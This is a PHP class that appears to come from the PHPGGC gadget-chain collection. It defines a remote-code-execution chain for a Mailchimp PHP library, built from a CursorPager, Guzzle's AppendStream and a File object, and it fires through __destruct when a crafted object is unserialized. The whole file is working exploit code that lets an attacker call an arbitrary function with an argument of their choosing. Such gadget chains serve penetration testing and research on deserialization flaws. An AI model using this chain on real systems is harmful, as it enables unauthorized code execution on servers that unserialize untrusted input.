<?php

namespace GadgetChain\Mailchimp;

class RCE1 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '1.0.3 <= 1.0.4+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Needs AppendStream of guzzlehttp/psr7 2.x, installed with Guzzle 7. Fails with guzzlehttp/psr7 3.x (Guzzle 8). The function is called once and no exception is thrown.';

    public function generate(array $parameters)
    {
        $pager = new \Mailchimp\Core\Pagination\CursorPager($parameters['function'], $parameters['parameter']);
        $stream = new \GuzzleHttp\Psr7\AppendStream($pager);

        return new \Mailchimp\Utils\File($stream);
    }
}
